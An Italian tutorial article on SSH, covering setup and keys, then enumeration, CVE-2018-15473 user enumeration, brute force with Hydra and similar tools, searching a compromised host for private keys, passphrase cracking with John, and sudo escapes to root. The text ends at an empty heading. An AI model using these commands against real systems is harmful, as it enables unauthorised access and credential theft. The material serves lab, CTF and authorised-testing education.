---
title: "SSH: cos'è, comandi, chiavi, attacchi alla porta 22 e difese"
slug: ssh
description: "SSH spiegato bene: come collegarsi, creare le chiavi e aprire tunnel, poi enumerazione, brute force e furto di chiavi sulla porta 22, con le difese da attivare."
image: /ssh.webp
draft: false
date: 2026-03-20T00:00:00.000Z
categories:
  - networking
subcategories:
  - porte
tags:
  - openssh
  - ssh-tunneling
featured: true
lastmod: 2027-01-01T00:00:00.000Z
---
**SSH è il protocollo che ti fa comandare un computer a distanza con una connessione cifrata, di solito sulla porta TCP 22.** Qui trovi i comandi per usarlo su Linux, macOS e Windows, poi le tecniche per attaccarlo in laboratorio, nelle CTF e nei test autorizzati, e le configurazioni che le fermano.

## Che cos'è SSH e come funziona

SSH sta per **Secure Shell**, «shell sicura». Ti dà il terminale di un'altra macchina come se fossi seduto lì davanti. Ha preso il posto di [Telnet](/articoli/porta-23-telnet/), che manda tutto in chiaro, password compresa. Oggi serve anche a copiare file, a pubblicare codice su GitHub e a far passare altri servizi dentro un canale cifrato.

Dall'altra parte c'è un programma in ascolto, `sshd`, di solito sulla porta TCP 22. A ogni collegamento succedono sempre le stesse cose, in questo ordine:

![Il collegamento SSH: prima il canale cifrato, poi la prova di chi sei](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDUzOSIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtJbCB0dW8gUEMgfCBTZXJ2ZXIgU1NIJnF1b3Q7LCAmcXVvdDsxICZndDsgMiB8IEFwcmUgbGEgY29ubmVzc2lvbmUgc3VsbGEgcG9ydGEgMjImcXVvdDssICZxdW90OzIgJmd0OyAxIHwgRGljZSBsYSBzdWEgdmVyc2lvbmUsIGluIGNoaWFybyZxdW90OywgJnF1b3Q7MiAmZ3Q7IDEgfCBNb3N0cmEgbGEgc3VhIGNoaWF2ZSBwdWJibGljYSZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCBDb25jb3JkYSBsZSBjaGlhdmkgZSBjaWZyYSBpbCBjYW5hbGUmcXVvdDssICZxdW90OzEgJmd0OyAyIHwgUHJvdmEgY2hpIHNlaSBjb24gcGFzc3dvcmQgbyBjaGlhdmUmcXVvdDssICZxdW90OzIgJmd0OyAxIHwgQXByZSBpbCB0ZXJtaW5hbGUmcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iNTM5IiBmaWxsPSIjNmIwMDAxIi8+CiAgPGxpbmUgeDE9IjE0NiIgeTE9Ijc1IiB4Mj0iMTQ2IiB5Mj0iNTI3IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjQxNCIgeTE9Ijc1IiB4Mj0iNDE0IiB5Mj0iNTI3IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPHJlY3QgeD0iOTYuOTcxMiIgeT0iODkiIHdpZHRoPSIzNjYuMDU4IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTExIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4xLiBBcHJlIGxhIGNvbm5lc3Npb25lIHN1bGxhIHBvcnRhIDIyPC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSIxMzgiIHgyPSI0MTAiIHkyPSIxMzgiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjExNS42NTMiIHk9IjE2MiIgd2lkdGg9IjMyOC42OTMiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIxODQiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjIuIERpY2UgbGEgc3VhIHZlcnNpb25lLCBpbiBjaGlhcm88L3RleHQ+CiAgPGxpbmUgeDE9IjQxNCIgeTE9IjIxMSIgeDI9IjE1MCIgeTI9IjIxMSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMTIwLjA4MyIgeT0iMjM1IiB3aWR0aD0iMzE5LjgzNCIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjI1NyIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+My4gTW9zdHJhIGxhIHN1YSBjaGlhdmUgcHViYmxpY2E8L3RleHQ+CiAgPGxpbmUgeDE9IjQxNCIgeTE9IjI4NCIgeDI9IjE1MCIgeTI9IjI4NCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iOTYuMjAwOCIgeT0iMzA4IiB3aWR0aD0iMzY3LjU5OCIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjMzMCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+NC4gQ29uY29yZGEgbGUgY2hpYXZpIGUgY2lmcmEgaWwgY2FuYWxlPC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSIzNTciIHgyPSI0MTAiIHkyPSIzNTciIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9Ijg2LjE4NTYiIHk9IjM4MSIgd2lkdGg9IjM4Ny42MjkiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSI0MDMiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjUuIFByb3ZhIGNoaSBzZWkgY29uIHBhc3N3b3JkIG8gY2hpYXZlPC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSI0MzAiIHgyPSI0MTAiIHkyPSI0MzAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjE3OC4yNDgiIHk9IjQ1NCIgd2lkdGg9IjIwMy41MDMiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSI0NzYiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjYuIEFwcmUgaWwgdGVybWluYWxlPC90ZXh0PgogIDxsaW5lIHgxPSI0MTQiIHkxPSI1MDMiIHgyPSIxNTAiIHkyPSI1MDMiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjIwIiB5PSIyNCIgd2lkdGg9IjI1MiIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMTQ2IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5JbCB0dW8gUEM8L3RleHQ+CiAgPHJlY3QgeD0iMjg4IiB5PSIyNCIgd2lkdGg9IjI1MiIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iNDE0IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5TZXJ2ZXIgU1NIPC90ZXh0Pgo8L3N2Zz4K)

Due passaggi interessano chi attacca. La versione viaggia prima della cifratura, quindi la legge chiunque. E la cifratura non aiuta se la password è debole o la chiave è finita nelle mani sbagliate: quasi tutti gli attacchi qui sotto passano da lì.

### SSH, Telnet, SFTP, TLS e VPN: che differenza c'è?

Sono nomi che si incontrano insieme, ma fanno lavori diversi:

| Nome | A che cosa serve | Differenza da SSH |
| --- | --- | --- |
| Telnet | Terminale a distanza, porta 23 | Manda tutto in chiaro. Se lo trovi acceso, spegnilo |
| SFTP | Copiare file | Viaggia dentro SSH: stessa porta e stesse credenziali |
| TLS (il vecchio SSL) e HTTPS | Cifrare siti e applicazioni, di solito sulla porta 443 | Protegge il traffico di un programma, non ti dà un terminale |
| VPN | Collegare il tuo dispositivo a un'intera rete | SSH ti porta su una macchina sola, o su una porta con un tunnel |
| RDP | Desktop remoto di Windows, porta 3389 | Mostra lo schermo, SSH solo il testo |

## Come collegarsi con SSH da Linux, macOS e Windows

Il comando è lo stesso ovunque. Apri il terminale (su Windows va bene il prompt dei comandi o PowerShell) e scrivi utente, chiocciola, indirizzo:

```bash
ssh user@server

# Server su un'altra porta
ssh -p 2222 user@server

# Esegue un comando solo ed esce
ssh user@server id
```

La prima volta il client dice che non conosce il server e mostra la sua impronta (un codice che identifica la chiave della macchina). Confrontala con quella che ti dà chi gestisce il server, poi scrivi `yes`. Se un giorno compare `REMOTE HOST IDENTIFICATION HAS CHANGED`, la chiave è diversa: o il server è stato reinstallato, o qualcuno si è messo in mezzo. Verifica prima di togliere la vecchia con `ssh-keygen -R <host>`.

### Attivare il server SSH su Ubuntu

Per entrare in una macchina Ubuntu, su quella macchina deve girare il server:

```bash
sudo apt install openssh-server

# Controlla la configurazione prima di ogni riavvio
sudo sshd -t
sudo systemctl restart ssh.service
```

`sshd -t` controlla la configurazione: se non risponde niente, è scritta bene. Fallo sempre prima di riavviare, perché con un errore il server può non ripartire e, se SSH è la tua unica strada, resti fuori. La configurazione sta in `/etc/ssh/sshd_config` e nei file dentro `/etc/ssh/sshd_config.d/`.

### Attivare il server SSH su Windows

Windows ha già client e server OpenSSH. Su Windows Server 2025 il server è installato e va solo avviato; sulle altre versioni aggiungi prima la funzionalità **OpenSSH Server**. Da PowerShell come amministratore:

```powershell
Start-Service sshd
Set-Service -Name sshd -StartupType 'Automatic'
```

La seconda riga lo fa ripartire a ogni accensione. Per amministrare Windows senza SSH c'è anche [WinRM sulla porta 5985](/articoli/porta-5985-winrm/).

## Chiavi SSH: crearle con ssh-keygen e usarle

Una chiave SSH è una coppia di file. La **privata** resta sul tuo computer, la **pubblica** (quella che finisce in `.pub`) si copia sul server. Di norma chi ha la privata entra senza conoscere la password dell'account.

```bash
# Crea la coppia
ssh-keygen -t ed25519

# Copia la chiave pubblica sul server
ssh-copy-id user@server
```

Scegli `ed25519`: è corta e veloce. RSA a 4096 bit serve solo con sistemi vecchi che non la conoscono. Quando `ssh-keygen` chiede la passphrase (una password che protegge il file), mettila: se ti rubano il file, chi lo ha preso deve ancora indovinarla. `ssh-copy-id` aggiunge la pubblica al file `~/.ssh/authorized_keys` del server, l'elenco delle chiavi che possono entrare.

Per GitHub la coppia è la stessa: incolla il contenuto di `id_ed25519.pub` nelle impostazioni del tuo account, poi prova:

```bash
ssh -T git@github.com
```

Se saluta con il tuo nome utente, funziona. Dice anche che non offre una shell, ed è normale.

### Chiavi SSH su Windows: ssh-keygen, PuTTY e PuTTYgen

Su Windows la strada corta è PowerShell: `ssh-keygen` c'è già. Manca solo `ssh-copy-id`, quindi la chiave pubblica si copia così:

```powershell
ssh-keygen -t ed25519
type $env:USERPROFILE\.ssh\id_ed25519.pub | ssh user@server "cat >> .ssh/authorized_keys"
```

Se il server è un altro Windows e l'utente è un amministratore, la chiave va invece in `C:\ProgramData\ssh\administrators_authorized_keys`. È un motivo comune per cui «la chiave è giusta ma non entra».

**PuTTY** è il client con le finestre. **PuTTYgen** è il programma che crea le sue chiavi, in un formato tutto suo, con estensione `.ppk`. OpenSSH non lo legge, quindi a volte devi convertire. In PuTTYgen carica il file ed esportalo in formato OpenSSH dal menu **Conversions**. Su Linux basta un comando:

```bash
# Da PuTTY a OpenSSH
puttygen key.ppk -O private-openssh -o id_key

# Da OpenSSH a PuTTY
puttygen id_key -o key.ppk
```

Serve anche nei test: un file `.ppk` trovato in una cartella condivisa è una chiave privata come le altre.

### Il file config per non riscrivere tutto

Con tanti server conviene il file `~/.ssh/config`. Con queste righe basta scrivere `ssh web`:

```text
Host web
    HostName 10.10.10.10
    User admin
    Port 2222
    IdentityFile ~/.ssh/id_ed25519
```

Per chi fa un test autorizzato è uno dei primi file da leggere su una macchina compromessa: dice dove l'utente può andare e con quale chiave.

## Enumerazione: che cosa racconta la porta 22

L'enumerazione (raccogliere informazioni prima di attaccare) parte dal banner, la riga con cui il server si presenta. Le prove con `127.0.0.1` in questa pagina vengono da un nostro server di laboratorio, OpenSSH 9.6p1 su Ubuntu, in ascolto sulla porta 2222.

```bash
nc -vn 127.0.0.1 2222
```

```text
SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.20
```

Qui leggi programma, versione e sistema. Attento alla parte finale: Ubuntu e Debian correggono le falle senza cambiare il numero di OpenSSH. Un «9.6p1» può essere già a posto, quindi confronta la versione completa del pacchetto con gli avvisi della distribuzione prima di scrivere «vulnerabile» in un report.

Poi chiedi al server che cosa accetta. Gli stessi controlli si fanno con [Nmap](/articoli/nmap/) e con [ssh-audit](/articoli/ssh-audit/):

```bash
# Versione e chiavi del server
nmap -sV -sC -p 22 <IP>

# SSH è nascosto su un'altra porta?
nmap -p- --open <IP>

# Metodi di accesso per un utente
nmap -p 22 --script ssh-auth-methods --script-args="ssh.user=root" <IP>

# Algoritmi: prima l'elenco semplice, poi quello con il giudizio
nmap -p 22 --script ssh2-enum-algos <IP>
ssh-audit <IP>

# Chiave pubblica del server
ssh-keyscan -t ed25519 <IP>
```

La risposta che decide il passo dopo è quella di `ssh-auth-methods`:

```text
| ssh-auth-methods:
|   Supported authentication methods:
|     publickey
|     password
|_    keyboard-interactive
```

- **C'è `password`**: ha senso provare credenziali.
- **C'è solo `publickey`**: il brute force non serve, bisogna trovare una chiave.
- **C'è `keyboard-interactive`**: può essere una normale password o un secondo fattore, si capisce provando a entrare.

Se `ssh-keyscan` restituisce la stessa chiave su due indirizzi, stai guardando la stessa macchina o due copie dello stesso disco. Gli algoritmi vecchi segnalati da `ssh-audit` vanno nel report, ma da soli non fanno entrare nessuno.

### Scoprire gli utenti validi (CVE-2018-15473)

Fino alla versione 7.7 compresa, OpenSSH risponde in modo diverso a una richiesta malformata se l'utente esiste. Con una lista di nomi ottieni quelli veri, senza conoscere nessuna password. [Metasploit](/articoli/metasploit/) ha il modulo pronto:

```text
msfconsole -q
use auxiliary/scanner/ssh/ssh_enumusers
set RHOSTS 10.10.10.10
set USER_FILE /usr/share/metasploit-framework/data/wordlists/unix_users.txt
run
```

Prima metti nella lista un nome inventato: se il modulo dice che esiste anche quello, il risultato non vale. Sulle versioni corrette i nomi si cercano altrove: sito, email, metadati dei documenti.

## Credenziali predefinite e brute force delle password

Serve un server che accetti `password`. Prima del brute force (provare password una dopo l'altra) prova quelle di fabbrica: bastano pochi tentativi e non lasciano una scia di errori.

| Sistema | Utente | Password |
| --- | --- | --- |
| Raspberry Pi (immagini vecchie) | `pi` | `raspberry` |
| Cisco | `cisco` | `cisco` |
| Macchine di prova Linux | `root` | `root`, `toor` |

Se non va, passa a una lista. [Hydra](/articoli/hydra/) è la scelta comune, [Medusa](/articoli/medusa/) fa lo stesso lavoro:

```bash
# Un utente, tante password
hydra -l admin -P passwords.txt -t 4 ssh://<IP>

# Lo stesso con Medusa
medusa -h <IP> -u admin -P passwords.txt -M ssh -t 4

# Alternative
ncrack -p 22 --user root -P passwords.txt <IP>
legba ssh --username admin --password passwords.txt --target <IP>:22
```

Contro il laboratorio, con una lista di tre password, Hydra risponde così:

```text
[2222][ssh] host: 127.0.0.1   login: lab   password: sunshine
1 of 1 target successfully completed, 1 valid password found
```

Resta su `-t 4`: con più tentativi insieme molti server chiudono le connessioni e perdi password buone senza accorgertene. Con una password sola e tanti utenti (`-L users.txt -p`) si parla di password spraying, che non blocca i singoli account.

Le versioni recenti di OpenSSH hanno anche un freno automatico, **PerSourcePenalties**: rifiutano per un po' l'indirizzo che sbaglia troppe volte, senza configurare niente. La 9.6 del nostro laboratorio non ce l'ha ancora. Se all'improvviso il server smette di rispondere solo a te, il motivo è spesso questo, oppure fail2ban.

### La stessa password su altre macchine

Una credenziale trovata va provata sul resto della rete compresa nel test: chi amministra spesso riusa la stessa.

```bash
crackmapexec ssh <SUBNET> -u admin -p <PASSWORD> --continue-on-success
```

Il segno `[+]` indica dove funziona. CrackMapExec non è più sviluppato: il suo erede è NetExec e il comando comincia con `netexec`. Le vecchie macchine Unix possono fidarsi l'una dell'altra anche senza password, con [rlogin sulla porta 513](/articoli/porta-513-rlogin/).

## Chiavi private rubate: trovarle, aprirle, usarle

Quando il server accetta solo chiavi, si cerca una chiave. Si trovano nelle cartelle personali, nei backup, nei repository Git e nelle condivisioni aperte, per esempio un [FTP con accesso anonimo](/articoli/porta-21-ftp/). Se hai già una shell sulla macchina:

```bash
find / -name authorized_keys 2>/dev/null
find / -name "id_*" 2>/dev/null

# File con qualsiasi nome che contengono una chiave privata
grep -lr "PRIVATE KEY" /home /root /opt /var 2>/dev/null
```

[SSH-KeyHunter](/articoli/ssh-keyhunter/) automatizza questa ricerca. Con la chiave in mano, controlla se è protetta e poi usala:

```bash
chmod 600 id_rsa

# Stampa la chiave pubblica solo se non c'è passphrase
ssh-keygen -y -P '' -f id_rsa

ssh -i id_rsa user@server
```

`ssh-keygen -y` stampa la chiave pubblica quando la privata è libera; altrimenti risponde `incorrect passphrase supplied`. In coda alla pubblica c'è spesso un commento con un nome e una macchina: è un buon indizio sul nome utente da provare. Senza `chmod 600` il client ignora la chiave perché altri utenti possono leggerla:

```text
Permissions 0644 for 'id_lab' are too open.
This private key will be ignored.
```

Se c'è la passphrase, si prova a indovinarla sul tuo computer, senza toccare il server:

```bash
ssh2john id_rsa > id_rsa.hash
john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash
```

`ssh2john` trasforma la chiave in un hash (un'impronta da cui si può solo provare a risalire alla password) e John la confronta con la lista. Con una passphrase lunga e casuale non arrivi in fondo, e nessun registro del server ti ha visto.

### Dalla chiave a root: una catena completa

In CTF la porta 22 è quasi sempre il secondo passo, non il primo:

![Una catena tipica da CTF: la chiave si trova altrove, SSH apre la porta, sudo porta a root](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDYyMyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7ZmxvdyZxdW90OywgWyZxdW90OyEgRlRQIGFub25pbW8gfCBOZWkgYmFja3VwIGMmI3gyNzvDqCB1bmEgY2hpYXZlIHByaXZhdGEmcXVvdDssICZxdW90OyEgUGFzc3BocmFzZSB8IEpvaG4gbGEgdHJvdmEgY29uIHVuYSBsaXN0YSBkaSBwYXJvbGUmcXVvdDssICZxdW90OyEgQWNjZXNzbyBTU0ggfCBMYSBjaGlhdmUgYXByZSBsYSBzZXNzaW9uZSBkaSB1biB1dGVudGUgbm9ybWFsZSZxdW90OywgJnF1b3Q7ISBzdWRvIG1hbCBjb25maWd1cmF0byB8IFVuIHByb2dyYW1tYSBpbm5vY3VvIGdpcmEgY29tZSByb290JnF1b3Q7LCAmcXVvdDshIFJvb3QgfCBRdWVsIHByb2dyYW1tYSBhcHJlIHVuYSBzaGVsbCZxdW90O11dIj4KICA8ZGVmcz4KICAgIDxtYXJrZXIgaWQ9ImFycm93IiB2aWV3Qm94PSIwIDAgMTAgMTAiIHJlZlg9IjkiIHJlZlk9IjUiIG1hcmtlcldpZHRoPSI4IiBtYXJrZXJIZWlnaHQ9IjgiIG9yaWVudD0iYXV0by1zdGFydC1yZXZlcnNlIj4KICAgICAgPHBhdGggZD0iTTAsMCBMMTAsNSBMMCwxMCB6IiBmaWxsPSIjZmZmZmZmIi8+CiAgICA8L21hcmtlcj4KICAgIDxtYXJrZXIgaWQ9ImFycm93UmVkIiB2aWV3Qm94PSIwIDAgMTAgMTAiIHJlZlg9IjkiIHJlZlk9IjUiIG1hcmtlcldpZHRoPSI4IiBtYXJrZXJIZWlnaHQ9IjgiIG9yaWVudD0iYXV0by1zdGFydC1yZXZlcnNlIj4KICAgICAgPHBhdGggZD0iTTAsMCBMMTAsNSBMMCwxMCB6IiBmaWxsPSIjZmYwMTAzIi8+CiAgICA8L21hcmtlcj4KICA8L2RlZnM+CiAgPHJlY3Qgd2lkdGg9IjU2MCIgaGVpZ2h0PSI2MjMiIGZpbGw9IiM2YjAwMDEiLz4KICA8cmVjdCB4PSIyNCIgeT0iMjQiIHdpZHRoPSI1MTIiIGhlaWdodD0iODMiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iNjIiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjQiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZjAxMDMiPjEuIEZUUCBhbm9uaW1vPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iODgiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTkiIGZvbnQtd2VpZ2h0PSI0MDAiIGZpbGw9IiNmZmZmZmYiPk5laSBiYWNrdXAgYyfDqCB1bmEgY2hpYXZlIHByaXZhdGE8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjEwNyIgeDI9IjI4MCIgeTI9IjE0NSIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3dSZWQpIi8+CiAgPHJlY3QgeD0iMjQiIHk9IjE0NyIgd2lkdGg9IjUxMiIgaGVpZ2h0PSI4MyIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIxODUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjQiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZjAxMDMiPjIuIFBhc3NwaHJhc2U8L3RleHQ+CiAgPHRleHQgeD0iMjgwIiB5PSIyMTEiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTkiIGZvbnQtd2VpZ2h0PSI0MDAiIGZpbGw9IiNmZmZmZmYiPkpvaG4gbGEgdHJvdmEgY29uIHVuYSBsaXN0YSBkaSBwYXJvbGU8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjIzMCIgeDI9IjI4MCIgeTI9IjI2OCIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3dSZWQpIi8+CiAgPHJlY3QgeD0iMjQiIHk9IjI3MCIgd2lkdGg9IjUxMiIgaGVpZ2h0PSI4MyIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIzMDgiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjQiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZjAxMDMiPjMuIEFjY2Vzc28gU1NIPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iMzM0IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE5IiBmb250LXdlaWdodD0iNDAwIiBmaWxsPSIjZmZmZmZmIj5MYSBjaGlhdmUgYXByZSBsYSBzZXNzaW9uZSBkaSB1biB1dGVudGUgbm9ybWFsZTwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMzUzIiB4Mj0iMjgwIiB5Mj0iMzkxIiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvd1JlZCkiLz4KICA8cmVjdCB4PSIyNCIgeT0iMzkzIiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjQzMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyNCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+NC4gc3VkbyBtYWwgY29uZmlndXJhdG88L3RleHQ+CiAgPHRleHQgeD0iMjgwIiB5PSI0NTciIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTkiIGZvbnQtd2VpZ2h0PSI0MDAiIGZpbGw9IiNmZmZmZmYiPlVuIHByb2dyYW1tYSBpbm5vY3VvIGdpcmEgY29tZSByb290PC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSI0NzYiIHgyPSIyODAiIHkyPSI1MTQiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9IjI0IiB5PSI1MTYiIHdpZHRoPSI1MTIiIGhlaWdodD0iODMiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iNTU0IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj41LiBSb290PC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iNTgwIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE5IiBmb250LXdlaWdodD0iNDAwIiBmaWxsPSIjZmZmZmZmIj5RdWVsIHByb2dyYW1tYSBhcHJlIHVuYSBzaGVsbDwvdGV4dD4KPC9zdmc+Cg==)

Appena dentro, chiedi a sudo che cosa puoi eseguire:

```bash
sudo -l

# Se vim è permesso senza password
sudo vim -c ':!/bin/bash'

# Se find è permesso senza password
sudo find /etc/passwd -exec /bin/bash \;
```

Sia `vim` sia `find` possono lanciare altri programmi. Se sudo li esegue come root, anche la shell che aprono è di root: `id` deve rispondere `uid=0(root)`.

### Chiavi deboli e certificati

